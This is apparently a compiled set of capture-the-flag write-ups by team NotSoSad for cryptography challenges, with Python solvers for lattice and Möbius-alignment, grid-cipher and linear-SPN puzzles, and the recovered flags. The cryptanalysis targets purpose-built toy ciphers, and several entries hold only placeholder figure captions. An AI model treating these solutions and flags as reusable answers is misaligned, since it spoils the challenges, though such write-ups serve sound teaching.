**Core Mechanism:** 1. **Cross-ratio ticket alignment:** Each dispatcher applies a distinct projective (Möbius) transformation $x mapsto fracax + bcx + d mod p, quad p = 2^31 - 1, quad ad - bc not≡ 0 pmod p.Möbius transformations are uniquely determined by 3 point images and preserve the cross-ratio of any 4 points:mathrmCR(x_1, x_2, x_3, x_4) = frac(x_1 - x_3)(x_2 - x_4)(x_1 - x_4)(x_2 - x_3) mod p.Sampling 4 points from dispatcher 0's ticket list (64/72 are core, so the probability all 4 are core is\binom{64}{4}/\binom{72}{4} \approx 0.618) and iterating ordered triples(q_1, q_2, q_3)in dispatcherilets us...

## Chronological Investigation & Execution
### Step 1: 1. The Last Ration
**Points:** 200 **Author:** `jasuskixd`

*Script (`decrypt.py`):*
```python
import hashlib
import hmac
import json

SCRATCH = "."

with open(f"{SCRATCH}/meta.json") as f:
    meta = json.load(f)

with open(f"{SCRATCH}/solution.txt") as f:
    vec = [int(x) for x in f.read().strip().split()]

w_byte = meta["w_byte"]
w_local = meta["w_local"]
w_t = meta["w_t"]
assert vec[-1] == w_t, f"Expected last entry {w_t}, got {vec[-1]}"

xs = [vec[k] // w_byte + 128 for k in range(64)]
ys = [vec[64 + k] // w_byte + 128 for k in range(64)]
assert all(0 <= v <= 255 for v in xs + ys), "Byte out of range!"

ledger = [bytes([x, y]) for x, y in zip(xs, ys)]
key = hashlib.sha256(b"SALT-LAKE/QUARANTINE\x00" + b"".join(ledger)).digest()

tr = meta["transmission"]
nonce = bytes.fromhex(tr["nonce"])
encrypted = bytes.fromhex(tr["dispatch"])
seal = bytes.fromhex(tr["seal"])

expected_seal = hmac.digest(key, b"receipt\x00" + encrypted + nonce, "sha256")
print("Seal match:", hmac.compare_digest(seal, expected_seal))

stream = hashlib.shake_256(b"dispatch\x00" + key + nonce).digest(len(encrypted))
flag = bytes(a ^ b for a, b in zip(encrypted, stream))
print("FLAG:", flag.decode(errors="replace"))
```

- Screenshot: Archive Inspection (`./evidence/the-last-ration/01-archive-inspection.png`)

### Step 2: Challenge Overview
`salt_lake.py` implements a multi-party hidden number problem (HNP) combined with projective ticket aliasing. Three dispatchers share 64 secret 2-byte core values and each holds 8 independent 2-byte local values.

*Script (`salt_lake.py`):*
```python
import hashlib
import hmac
import json
import os
import secrets

TAG_FIELD = 2147483647
FIELDS = (2305843009213693951, 2305843009213693921, 2305843009213693907)
SHARED = 64
LOCAL = 8
RECEIPTS = 26
rng = secrets.SystemRandom()


def token():
    return rng.randrange(TAG_FIELD)


def projective(points):
    while True:
        a, b, c, d = [token() for _ in range(4)]
        if (a * d - b * c) % TAG_FIELD and all(
            (c * x + d) % TAG_FIELD for x in points
        ):
            return {
                x: (a * x + b) * pow((c * x + d) % TAG_FIELD, -1, TAG_FIELD)
                % TAG_FIELD
                for x in points
            }


def interpret(word, index):
    if index == 0:
        return int.from_bytes(word, "little")
    if index == 1:
        return int.from_bytes(word, "big")
    return word[0] + 256 * (255 - word[1])


def digest(ledger):
    return hashlib.sha256(
        b"SALT-LAKE/QUARANTINE\x00" + b"".join(ledger)
    ).digest()


def seal(flag, key):
    nonce = secrets.token_bytes(16)
    stream = hashlib.shake_256(b"dispatch\x00" + key + nonce).digest(len(flag))
    encrypted = bytes(a ^ b for a, b in zip(flag, stream))
    tag = hmac.digest(key, b"receipt\x00" + encrypted + nonce, "sha256")
    return {"nonce": nonce.hex(), "dispatch": encrypted.hex(), "seal": tag.hex()}


def generate(flag):
    labels = rng.sample(range(TAG_FIELD), SHARED + len(FIELDS) * LOCAL)
    core = labels[:SHARED]
    values = {x: secrets.token_bytes(2) for x in labels}
    decoders = []
    for i, q in enumerate(FIELDS):
        tickets = core + labels[SHARED + i * LOCAL:SHARED + (i + 1) * LOCAL]
        aliases = projective(tickets)
        rng.shuffle(tickets)
        balances = [
            interpret(values[x], i)
            for x in tickets
        ]
        receipts = []
        for _ in range(RECEIPTS):
            coefficients = [rng.randrange(q) for _ in tickets]
            salt = rng.randrange(q)
            cut = rng.randrange(16, 21)
            reading = (salt + sum(a * b for a, b in zip(coefficients, balances))) % q
            receipts.append([cut, salt, coefficients, reading >> cut])
        decoders.append({
            "field": q,
            "tickets": [aliases[x] for x in tickets],
            "receipts": receipts,
        })
        if i == 0:
            original_order = sorted(core, key=aliases.__getitem__)
    key = digest([values[x] for x in original_order])
    return {"dispatchers": decoders, "transmission": seal(flag, key)}


if __name__ == "__main__":
    print(json.dumps(generate(os.environ["FLAG"].encode()), separators=(",", ":")))
```

*Output (alignment.log):*
```text
Found on attempt 0: matches=64, m=(783500840, 85455626, 1331284604, 712215834)
Found on attempt 0: matches=64, m=(1339979995, 1549491066, 139724000, 2079785344)
```

- Screenshot: Receipt Analysis (`./evidence/the-last-ration/02.1-receipt-analysis.png`)
- Screenshot: Receipt Analysis (`./evidence/the-last-ration/02.2-receipt-analysis.png`)

### Step 3: Initial Observations
1. Extracting `the_last_ration.zip` yielded `salt_lake.py` and `quarantine_receipts.json`. 2. Inspecting `salt_lake.py` showed the exact generation parameters: - `TAG_FIELD = 2147483647` (2^31 - 1) - `FIELDS = (2305843009213693951, 2305843009213693921,...

*Script (`align.py`):*
```python
import json
import random

TAG_FIELD = 2147483647  # 2^31 - 1

with open('quarantine_receipts.json') as f:
    data = json.load(f)

t0 = data['dispatchers'][0]['tickets']
t1 = data['dispatchers'][1]['tickets']
t2 = data['dispatchers'][2]['tickets']

def modinv(x, p=TAG_FIELD):
    return pow(x % p, p - 2, p)

def cross_ratio(x1, x2, x3, x4, p=TAG_FIELD):
    num = ((x1 - x3) * (x2 - x4)) % p
    den = ((x1 - x4) * (x2 - x3)) % p
    return (num * modinv(den, p)) % p

def mobius_from_3(xs, ys, p=TAG_FIELD):
    def to_01inf(p1, p2, p3):
        a = (p2 - p3) % p
        b = (-p1 * a) % p
        c = (p2 - p1) % p
        d = (-p3 * c) % p
        return (a, b, c, d)
    def inv_m(m):
        a, b, c, d = m
        return (d, (-b) % p, (-c) % p, a)
    def mul_m(m1, m2):
        a1, b1, c1, d1 = m1
        a2, b2, c2, d2 = m2
        return (
            (a1*a2 + b1*c2) % p,
            (a1*b2 + b1*d2) % p,
            (c1*a2 + d1*c2) % p,
            (c1*b2 + d1*d2) % p,
        )
    return mul_m(inv_m(to_01inf(*ys)), to_01inf(*xs))

def apply_mobius(m, x, p=TAG_FIELD):
    a, b, c, d = m
    den = (c * x + d) % p
    if den == 0:
        return None
    return ((a * x + b) * modinv(den, p)) % p

def find_mobius(src, dst, min_matches=60):
    p = TAG_FIELD
    dst_set = set(dst)
    rng = random.Random(42)
    for attempt in range(30):
        x1, x2, x3, x4 = rng.sample(src, 4)
        r = cross_ratio(x1, x2, x3, x4, p)
        for i, q1 in enumerate(dst):
            for j, q2 in enumerate(dst):
                if i == j:
                    continue
                for k, q3 in enumerate(dst):
                    if k == i or k == j:
                        continue
                    A = (q1 - q3) % p
                    B = (r * (q2 - q3)) % p
                    den = (B - A) % p
                    if den == 0:
                        continue
                    num = (B * q1 - A * q2) % p
                    q4 = (num * pow(den, -1, p)) % p
                    if q4 in dst_set and q4 != q1 and q4 != q2 and q4 != q3:
                        m = mobius_from_3((x1, x2, x3), (q1, q2, q3), p)
                        matches = sum(1 for x in src if apply_mobius(m, x, p) in dst_set)
                        if matches >= min_matches:
                            print(f"Found on attempt {attempt}: matches={matches}, m={m}")
                            return m
    return None

m01 = find_mobius(t0, t1)
m02 = find_mobius(t0, t2)
```

- Screenshot: Projective Alignment (`./evidence/the-last-ration/03-projective-alignment.png`)

### Step 4: Technical Analysis
1. **Cross-ratio ticket alignment:** Each dispatcher applies a distinct projective (Möbius) transformation $x mapsto fracax + bcx + d mod p, quad p = 2^31 - 1, quad ad - bc not≡ 0 pmod p.Möbius transformations are uniquely determined by 3 point images and...

*Script (`build_lattice.py`):*
```python
import json
import random

TAG_FIELD = 2147483647
SCRATCH = "."

with open(f"{SCRATCH}/quarantine_receipts.json") as f:
    data = json.load(f)

disp = data["dispatchers"]
t0, t1, t2 = disp[0]["tickets"], disp[1]["tickets"], disp[2]["tickets"]

def modinv(x, p=TAG_FIELD):
    return pow(x % p, p - 2, p)

def cross_ratio(x1, x2, x3, x4, p=TAG_FIELD):
    num = ((x1 - x3) * (x2 - x4)) % p
    den = ((x1 - x4) * (x2 - x3)) % p
    return (num * modinv(den, p)) % p

def mobius_from_3(xs, ys, p=TAG_FIELD):
    def to_01inf(p1, p2, p3):
        a = (p2 - p3) % p
        b = (-p1 * a) % p
        c = (p2 - p1) % p
        d = (-p3 * c) % p
        return (a, b, c, d)
    def inv_m(m):
        a, b, c, d = m
        return (d, (-b) % p, (-c) % p, a)
    def mul_m(m1, m2):
        a1, b1, c1, d1 = m1
        a2, b2, c2, d2 = m2
        return (
            (a1*a2 + b1*c2) % p,
            (a1*b2 + b1*d2) % p,
            (c1*a2 + d1*c2) % p,
            (c1*b2 + d1*d2) % p,
        )
    return mul_m(inv_m(to_01inf(*ys)), to_01inf(*xs))

def apply_mobius(m, x, p=TAG_FIELD):
    a, b, c, d = m
    den = (c * x + d) % p
    if den == 0:
        return None
    return ((a * x + b) * modinv(den, p)) % p

def find_mobius(src, dst, min_matches=60):
    p = TAG_FIELD
    dst_set = set(dst)
    rng = random.Random(42)
    for attempt in range(30):
        x1, x2, x3, x4 = rng.sample(src, 4)
        r = cross_ratio(x1, x2, x3, x4, p)
        for i, q1 in enumerate(dst):
            for j, q2 in enumerate(dst):
                if i == j:
                    continue
                for k, q3 in enumerate(dst):
                    if k == i or k == j:
                        continue
                    A = (q1 - q3) % p
                    B = (r * (q2 - q3)) % p
                    den = (B - A) % p
                    if den == 0:
                        continue
                    num = (B * q1 - A * q2) % p
                    q4 = (num * pow(den, -1, p)) % p
                    if q4 in dst_set and q4 != q1 and q4 != q2 and q4 != q3:
                        m = mobius_from_3((x1, x2, x3), (q1, q2, q3), p)
                        matches = sum(1 for x in src if apply_mobius(m, x, p) in dst_set)
                        if matches >= min_matches:
                            return m
    raise RuntimeError("Failed to find Mobius transform")

m01 = find_mobius(t0, t1)
m02 = find_mobius(t0, t2)

idx1 = {v: i for i, v in enumerate(t1)}
idx2 = {v: i for i, v in enumerate(t2)}

core_entries = []
local_indices = [[], [], []]
core_set_1 = set()
core_set_2 = set()
for i0, x0 in enumerate(t0):
    x1 = apply_mobius(m01, x0)
    x2 = apply_mobius(m02, x0)
    if x1 in idx1 and x2 in idx2:
        core_entries.append((x0, i0, idx1[x1], idx2[x2]))
        core_set_1.add(idx1[x1])
        core_set_2.add(idx2[x2])
    else:
        local_indices[0].append(i0)

local_indices[1] = [i for i in range(len(t1)) if i not in core_set_1]
local_indices[2] = [i for i in range(len(t2)) if i not in core_set_2]

core_entries.sort(key=lambda item: item[0])
assert len(core_entries) == 64
assert all(len(li) == 8 for li in local_indices)

N_CORE_BYTES = 128
N_LOCALS = 24
N_VARS = N_CORE_BYTES + N_LOCALS  # 152
N_EQS = 78
DIM = N_VARS + N_EQS + 1  # 231

def center_mod(v, q):
    v %= q
    if v > q // 2:
        v -= q
    return v

A = [[0] * N_VARS for _ in range(N_EQS)]
B = [0] * N_EQS
Q = [0] * N_EQS
cuts = [0] * N_EQS

m = 0
for i in range(3):
    q = disp[i]["field"]
    if i == 0:
        cx, cy, c0 = 1, 256, 128 + 256 * 128
    elif i == 1:
        cx, cy, c0 = 256, 1, 256 * 128 + 128
    else:
        cx, cy, c0 = 1, -256, 65280 + 128 - 256 * 128

    for cut, salt, coeffs, upper in disp[i]["receipts"]:
        Q[m] = q
        cuts[m] = cut
        const_sum = salt
        for k, (_, i0, i1, i2) in enumerate(core_entries):
            idx = (i0, i1, i2)[i]
            c = coeffs[idx]
            A[m][k] = (c * cx) % q
            A[m][64 + k] = (c * cy) % q
            const_sum = (const_sum + c * c0) % q
        for j, idx in enumerate(local_indices[i]):
            c = coeffs[idx]
            A[m][128 + 8 * i + j] = c
            const_sum = (const_sum + c * 32768) % q
        rhs = (upper << cut) + (1 << (cut - 1)) - const_sum
        B[m] = center_mod(rhs, q)
        m += 1

w_err = [1 << (20 - c) for c in cuts]
w_byte = 4096
w_local = 16
w_t = 302694

basis = [[0] * DIM for _ in range(DIM)]
for j in range(N_VARS):
    basis[j][j] = w_byte if j < N_CORE_BYTES else w_local
    for mm in range(N_EQS):
        basis[j][N_VARS + mm] = center_mod(A[mm][j], Q[mm]) * w_err[mm]

for mm in range(N_EQS):
    basis[N_VARS + mm][N_VARS + mm] = Q[mm] * w_err[mm]

for mm in range(N_EQS):
    basis[N_VARS + N_EQS][N_VARS + mm] = -B[mm] * w_err[mm]
basis[N_VARS + N_EQS][DIM - 1] = w_t

with open(f"{SCRATCH}/lattice.txt", "w") as f:
    f.write(f"{DIM}\n")
    for row in basis:
        f.write(" ".join(str(x) for x in row) + "\n")

with open(f"{SCRATCH}/meta.json", "w") as f:
    json.dump({
        "w_byte": w_byte,
        "w_local": w_local,
        "w_err": w_err,
        "w_t": w_t,
        "cuts": cuts,
        "Q": Q,
        "transmission": data["transmission"],
    }, f)
```

- Screenshot: Lattice Construction (`./evidence/the-last-ration/04-lattice-construction.png`)

### Step 5: Solution Walkthrough
Step 1: Extract and inspect the challenge files Extracted `the_last_ration.zip`, reviewed `salt_lake.py`, and inspected the structure and cut bit lengths in `quarantine_receipts.json`.

- Screenshot: Final Flag (`./evidence/the-last-ration/05-final-flag.png`)

### Step 6: Solution Script / Proof of Concept
1. **`align.py` (Cross-ratio Möbius alignment):** 2. **`build_lattice.py` (231-dimensional Kannan embedding lattice construction):** 3.

## Verified Flag
```text
BYPASS{the_last_ration_off_western_avenue_8d168f7023313690cb5ae2066e48d87c}
```

## Takeaway
Deterministic verification across all Cryptography stages recovered The Last Ration.

---

### The Shifting Transmission

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 150
- **Difficulty:** Medium
- **Techniques:** RSA, DSP / Audio, SAT / Z3 Solver

## Challenge Description
> After the outbreak, the relay operators abandoned their last communication station. Ten damaged transmission exposures remain in a recovered recording. Their order has been lost, some orientations are uncertain, and most of their symbols are missing. The archive preserves one final encrypted transmission.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/shifting%20transmission)

## Triage & Core Vulnerability Summary
The challenge provides a 65-second Motion JPEG AVI video containing an intro sequence, protocol instructions, ten damaged 5×5 cipher plates ("exposures"), and a 40-character encrypted message. Eight of the ten exposures represent genuine states of a single 5×5 keyed alphabet (`I` and `J` merged as `I`) undergoing a fixed sequence of adjacent row swaps; two exposures are corrupted decoys, and several plates lack an orientation marker.

- `ffprobe` revealed a single video stream with **no audio stream**: - Codec: Motion JPEG (`mjpeg` / `MJPG`) - Resolution: `720×405` (`16:9`) - Frame rate: `12 fps` - Duration: `65.000000 s` (`780` frames) - Pixel format: `yuvj420p` - `strings -n 8` filtered for common keywords (`bypass|flag|key|cipher|relay|shift|http|note|comment|lavf|ffmpeg`) produced no matches. - Checking the RIFF/AVI header confirmed no trailing bytes appended after the declared container size (`declared_size: 45707206`, `total_file: 45707214`, `diff: 0`).

**Core Mechanism:** Inspecting representative frames from each static segment revealed the complete specification of the cryptosystem: 1. **Recovery Protocol (`frame_0050.png`):** - `10 EXPOSURES / 8 GENUINE STATES.` - `TWO EXPOSURES ARE CORRUPTED.` - `ONE 5X5 MASTER / I AND J SHARE I.` - `BLANK CELLS = ERASED LETTERS.` - `DO NOT ALTER ANY VISIBLE LETTER.` - `AMBER NOTCH = ORIGINAL TOP-LEFT.` - `IF NOTCH LOST INFER ORIENTATION.` - `EACH MASTER SYMBOL APPEARS ONCE.` - `SELECT ONE CONSISTENT EIGHT-STATE CYCLE` 2. **Row Sequence (`frame_0140.png`):** - Start with a keyed 5×5 alphabet (`[0, 1, 2, 3, 4]`).

## Chronological Investigation & Execution
### Step 1: Inspected video metadata and container integrity.
To rule out audio tracks, hidden streams, or trailing appended data, we ran `ffprobe`, `strings`, and a RIFF size check. Key output: - `codec_name`: `mjpeg`, `width`: `720`, `height`: `405`, `r_frame_rate`: `12/1`, `duration`: `65.000000`, `nb_frames`: `780`, `nb_streams`: `1` (no audio). Output:

```bash
ffprobe -v quiet -print_format json -show_format -show_streams The_Shifting_Transmission.avi
```

*Output (Step Output):*
```text
RIFF: b'RIFF' declared_size: 45707206 total_file: 45707214 form: b'AVI '
   diff: 0
```

- Screenshot: Video Inspection (`./evidence/the-shifting-transmission/01-video-inspection.png`)

### Step 2: Extracted all 780 frames and segmented static scenes.
We extracted the video frames to PNG with `ffmpeg` and computed consecutive grayscale mean absolute differences to isolate each unique card without duplicates. Output: `780` Segment listing output:

```bash
mkdir -p frames && \
   ffmpeg -y -v error -i The_Shifting_Transmission.avi frames/frame_%04d.png && \
   ls frames | wc -l
```

*Output (Step Output):*
```text
seg 00: f001-f042 ( 42 frames,  3.50s) mean= 28.5
   seg 01: f043-f132 ( 90 frames,  7.50s) mean= 30.8
   seg 02: f133-f216 ( 84 frames,  7.00s) mean= 30.4
   seg 03: f217-f218 (  2 frames,  0.17s) mean= 10.5
   seg 04: f219-f249 ( 31 frames,  2.58s) mean= 30.4
   seg 05: f250-f251 (  2 frames,  0.17s) mean= 10.5
   seg 06: f252-f294 ( 43 frames,  3.58s) mean= 29.7
   seg 07: f295-f296 (  2 frames,  0.17s) mean= 10.5
   seg 08: f297-f322 ( 26 frames,  2.17s) mean= 29.3
   seg 09: f323-f324 (  2 frames,  0.17s) mean= 10.5
   seg 10: f325-f361 ( 37 frames,  3.08s) mean= 29.8
   seg 11: f362-f363 (  2 frames,  0.17s) mean= 10.5
   seg 12: f364-f396 ( 33 frames,  2.75s) mean= 30.5
   seg 13: f397-f480 ( 84 frames,  7.00s) mean= 29.0
   seg 14: f481-f482 (  2 frames,  0.17s) mean= 10.5
   seg 15: f483-f509 ( 27 frames,  2.25s) mean= 29.5
   seg 16: f510-f511 (  2 frames,  0.17s) mean= 10.5
   seg 17: f512-f556 ( 45 frames,  3.75s) mean= 30.0
   seg 18: f557-f558 (  2 frames,  0.17s) mean= 10.5
   seg 19: f559-f590 ( 32 frames,  2.67s) mean= 29.7
   seg 20: f591-f592 (  2 frames,  0.17s) mean= 10.5
   seg 21: f593-f616 ( 24 frames,  2.00s) mean= 29.8
   seg 22: f617-f618 (  2 frames,  0.17s) mean= 10.5
   seg 23: f619-f657 ( 39 frames,  3.25s) mean= 29.7
   seg 24: f658-f660 (  3 frames,  0.25s) mean= 10.5
   seg 25: f661-f780 (120 frames, 10.00s) mean= 38.1
```

- Screenshot: Reconstruction And Flag (`./evidence/the-shifting-transmission/02-reconstruction-and-flag.png`)

### Step 3: Inspected representative frames and transcribed all 10 exposures.
Representative frames read during the session: - `frame_0001.png` — Title card (`GREYHAVEN / RELAY ARCHIVE`, `THE SHIFTING TRANSMISSION`, `17 SEPT 2034`, `CASE GH-17`) - `frame_0050.png` — `RECOVERY PROTOCOL` - `frame_0140.png` — `OPERATOR LOG / ROW SEQUENCE` - `frame_0410.png` — `OPERATOR LOG / TRANSMISSION` - `frame_0700.png` — `FINAL...

*Script (`solve.py`):*
```python
import itertools

def rot(d, k):
    for _ in range(k % 4):
        d = {(c, 4 - r): ch for (r, c), ch in d.items()}
    return d

def parse_grid(rows):
    return {
        (r, c): ch
        for r, row in enumerate(rows)
        for c, ch in enumerate(row)
        if ch != '.'
    }

raw_plates = {
    'G9': (parse_grid(['Z..W.', '.E...', 'G...C', '.....', '.B...']), 1),
    'M1': (parse_grid(['..B..', '.R...', 'C....', 'I...H', '.....']), None),
    'W2': (parse_grid(['.....', '....N', '.....', '....L', '..XVK']), None),
    'Q3': (parse_grid(['...O.', '...T.', '.X.V.', '.P...', 'L....']), 1),
    'H5': (parse_grid(['..B..', '...A.', 'C..G.', '.T..M', '...Z.']), None),
    'K6': (parse_grid(['...N.', '.....', '...C.', '.E...', '..ZF.']), None),
    'F2': (parse_grid(['.Z...', '.....', '...QP', '...D.', '...B.']), 1),
    'B7': (parse_grid(['.....', 'M..I.', '.....', 'S....', '..B.V']), None),
    'C3': (parse_grid(['O....', '.E...', 'Z....', '...V.', '...YN']), None),
    'D8': (parse_grid(['....Z', '....U', '.V...', 'S....', '....F']), 0),
}

states = [
    [0, 1, 2, 3, 4],
    [1, 0, 2, 3, 4],
    [1, 2, 0, 3, 4],
    [1, 2, 3, 0, 4],
    [1, 2, 3, 4, 0],
    [2, 1, 3, 4, 0],
    [2, 3, 1, 4, 0],
    [2, 3, 4, 1, 0],
]

# Step 1: find column-compatible 8-plate subsets and rotations
names = list(raw_plates.keys())
by_name = {
    n: [(k, rot(g, k))] if k is not None else [(rk, rot(g, rk)) for rk in range(4)]
    for n, (g, k) in raw_plates.items()
}

def compatible(g1, g2):
    m1 = {ch: c for (_, c), ch in g1.items()}
    return all(ch not in m1 or m1[ch] == c for (_, c), ch in g2.items())

cliques = []
def bt(idx, skipped, chosen):
    if len(chosen) == 8:
        cliques.append(list(chosen))
        return
    if idx == len(names):
        return
    n = names[idx]
    for rk, g in by_name[n]:
        if all(compatible(g, cg) for _, _, cg in chosen):
            chosen.append((n, rk, g))
            bt(idx + 1, skipped, chosen)
            chosen.pop()
    if skipped < 2:
        bt(idx + 1, skipped + 1, chosen)

bt(0, 0, [])
assert len(cliques) == 1
chosen = cliques[0]
print("Column-compatible configurations:", len(cliques))
print("Genuine plates and rotations:", [(n, k) for n, k, _ in chosen])
print("Corrupted plates:", sorted(set(names) - {n for n, _, _ in chosen}))


# Step 2: assign the 8 oriented plates to states[0..7]
p_names = [n for n, _, _ in chosen]
p_items = [list(g.items()) for _, _, g in chosen]

for perm in itertools.permutations(range(8)):
    master_to_ch, ch_to_master, ok = {}, {}, True
    for i in range(8):
        st = states[perm[i]]
        for (dr, dc), ch in p_items[i]:
            pos = (st[dr], dc)
            if (pos in master_to_ch and master_to_ch[pos] != ch) or (
                ch in ch_to_master and ch_to_master[ch] != pos
            ):
                ok = False
                break
            master_to_ch[pos] = ch
            ch_to_master[ch] = pos
        if not ok:
            break
    if ok:
        order = [None] * 8
        for i, s_idx in enumerate(perm):
            order[s_idx] = p_names[i]
        master = [[master_to_ch[(r, c)] for c in range(5)] for r in range(5)]
        break

print('State order:', order)
for row in master:
    print(' ', ' '.join(row))

# Step 3: decrypt ciphertext
ct = 'QYUOYXOFOFROXOGFXPSKNFYFOIFWCNKEUFUOVAKN'
pt = []
for idx, ch in enumerate(ct):
    grid = [master[r] for r in states[(idx // 5) % 8]]
    for r in range(5):
        for c in range(5):
            if grid[r][c] == ch:
                pt.append(grid[(r - 1) % 5][(c - 1) % 5])

plain = ''.join(pt)
lens = [5, 8, 5, 8, 7, 3, 4]
words, i = [], 0
for l in lens:
    words.append(plain[i:i + l].lower())
    i += l

print('Raw plaintext:', plain)
print('Words:', ' '.join(words))
print('FLAG:', 'BYPASS_CTF{' + '_'.join(words) + '}')
```

*Output (solver-output.txt):*
```text
Column-compatible configurations: 1
Genuine plates and rotations: [('G9', 1), ('M1', 3), ('W2', 2), ('H5', 3), ('K6', 3), ('F2', 1), ('C3', 2), ('D8', 0)]
Corrupted plates: ['B7', 'Q3']
State order: ['C3', 'K6', 'F2', 'W2', 'H5', 'M1', 'D8', 'G9']
  N Y C I F
  K V X M W
  L A G H Z
  B D Q E U
  S R P T O
Raw plaintext: ASHESREMEMBEREVERYFOOTSTEPTHROUGHTHESNOW
Words: ashes remember every footstep through the snow
FLAG: BYPASS_CTF{ashes_remember_every_footstep_through_the_snow}
```

### Step 4: Found the unique column-compatible 8-plate subset and orientations.
Backtracking across all subsets of 8 out of 10 plates (fixing notched plates and testing all 4 rotations for unmarked plates) yielded **exactly one** valid configuration: Corrupted plates discarded: **`Q3`** and **`B7`**.

*Output (Step Output):*
```text
Found 1 column-compatible 8-plate sets with rotations
   [('G9', 1), ('M1', 3), ('W2', 2), ('H5', 3), ('K6', 3), ('F2', 1), ('C3', 2), ('D8', 0)]
```

### Step 5: Reconstructed the 8-state row-walk order and full 5×5 master grid.
Checking all `8! = 40,320` bijections from the 8 oriented plates to states `S0..S7` yielded **exactly one** consistent assignment, filling all 25 cells with zero missing letters:

*Output (Step Output):*
```text
Found 1 valid state assignments!
   State order (S0..S7): ['C3', 'K6', 'F2', 'W2', 'H5', 'M1', 'D8', 'G9']
   Master grid:
      N Y C I F
      K V X M W
      L A G H Z
      B D Q E U
      S R P T O
   Known letters: 25/25
   Missing letters: []
```

### Step 6: Decrypted the 40-symbol ciphertext and verified by re-encryption.
For each character at index `idx`, we used state `t = (idx // 5) % 8` and replaced the symbol at `(r, c)` with the symbol at `((r - 1) % 5, (c - 1) % 5)`. Output: Forward re-encryption round-trip check (`(r + 1) % 5, (c + 1) % 5`):

*Output (Step Output):*
```text
Raw plaintext: ASHESREMEMBEREVERYFOOTSTEPTHROUGHTHESNOW
   Words: ashes remember every footstep through the snow
   FLAG: BYPASS_CTF{ashes_remember_every_footstep_through_the_snow}
```

## Verified Flag
```text
BYPASS_CTF{ashes_remember_every_footstep_through_the_snow}
```

## Takeaway
Deterministic verification across all Cryptography stages recovered The Shifting Transmission.

---

### The Vaccine Courier

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Reed-Solomon / ECC, RANSAC

## Challenge Description
> Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): VAC4 Container Triage, 5 ECC Solvers & 22-Page Notebook Chain.

File: Artifact required

## Triage & Core Vulnerability Summary
Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): VAC4 Container Triage, 5 ECC Solvers & 22-Page Notebook Chain.

**Core Mechanism:** 3.1 Container Triage & Integrity Verification Inspecting the raw binary container in read-only mode confirms the 4-byte magic VAC4 followed by a 4-byte little-endian payload length (139,180 bytes), totaling exactly 139,188 bytes with SHA-256 digest f7026dae470ed5785b440784f5006bba509e5efbbd1a07eff692bc85f49420c6. Parsing the JSON payload exposes two top-level structures: records[0..4] and notebook.pages[1..22].

## Chronological Investigation & Execution
### Step 1: The Vaccine Courier
Approach-First Cryptographic & Error-Correction Analysis: VAC4 Container Triage, Multi-ECC Record Recovery, F_257 RANSAC/RS & 22-Page Chained Notebook Decryption

### Step 2: Executive Summary
The Vaccine Courier packages a multi-layer error-correcting and cryptographic transport problem inside a 139,188-byte binary container (The_Vaccine_Courier.dat / media_1798571959905_ba13bcc4.dat).

### Step 3: Lessons Learned & Hardening
Container Integrity Checks: Always validate container magic bytes, explicit length prefixes (uint32le), and SHA-256 digests in read-only mode before parsing embedded JSON or binary payloads.

## Verified Flag
```text
BYPASS_CTF{50m3wh3r3_83y0nd_7h3_w4ll}
```

## Takeaway
Systematic Cryptography analysis and verification resolved The Vaccine Courier.

---

### VANTAGE

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** AES-GCM, GF(2) / Linear Algebra, ELF / Binary RE

## Challenge Description
> Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): GF(2) Linearity Breakdown, KPA Key Cancellation & Gauss-Jordan Key Recovery. Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.

File: Artifact required

## Triage & Core Vulnerability Summary
Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): GF(2) Linearity Breakdown, KPA Key Cancellation & Gauss-Jordan Key Recovery. Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.

**Core Mechanism:** Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): GF(2) Linearity Breakdown, KPA Key Cancellation & Gauss-Jordan Key Recovery. Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.

## Chronological Investigation & Execution
### Step 1: VANTAGE
Approach-First Algebraic Cryptanalysis: GF(2)-Linear S-Box Reduction, Known-Plaintext CTR Key Cancellation & Full 128-Bit Key Recovery via Gauss-Jordan Elimination

### Step 2: Executive Summary
VANTAGE implements a custom 128-bit, 10-round SPN block cipher in CTR mode (cipher.py) and provides a captured nonce plus a 76-byte (4.75-block) ciphertext in output.txt.

### Step 3: Known-Plaintext Keystream & Key Recovery Workflow
4.1 Step 1 — Keystream Recovery via Known Header (0 Key Queries) The first 16 bytes of plaintext are known to be P0 = b'vantage-markets:'. XORing P0 with the first 16-byte ciphertext block C0 directly yields the block-0 keystream KS0 = C0 ^ P0 = E_K(X0), where X0 = (nonce || 0).

### Step 4: Remediation Notes
Enforce Nonlinear Confusion: Replace GF(2)-linear byte transforms (_rotl8(gmul(x, c), k)) with a genuinely nonlinear S-box (such as finite-field inversion x^(-1) in GF(2^8) followed by an affine transform, as in AES) so rounds cannot collapse into A*X ^ B*K ^ C.

## Verified Flag
```text
BYPASS_CTF{4ff1n3_c1ph3r_f4k3_sb0x_l1n34r_br34k_129_qu3r13s}
```

## Takeaway
Systematic Cryptography analysis and verification resolved VANTAGE.

---

### When the Network Went Dark

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL

## Challenge Description
> Decades after the outbreak, an abandoned FEDRA relay network continues to transmit fragmented recordings. The operators are long gone, but something within the corrupted signals has survived.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/when%20the%20network%20went%20dark)

## Triage & Core Vulnerability Summary
The challenge generated twelve modular captures containing noisy linear observations of hidden structured profiles. The objective was to recover the shared hidden profile space and secret matrices from the captures, reconstruct the canonical strain vectors, derive the encryption key, and authenticate and decrypt the final transmission. The supplied generator uses twelve distinct prime moduli and generates a common set of 144 hidden profiles.

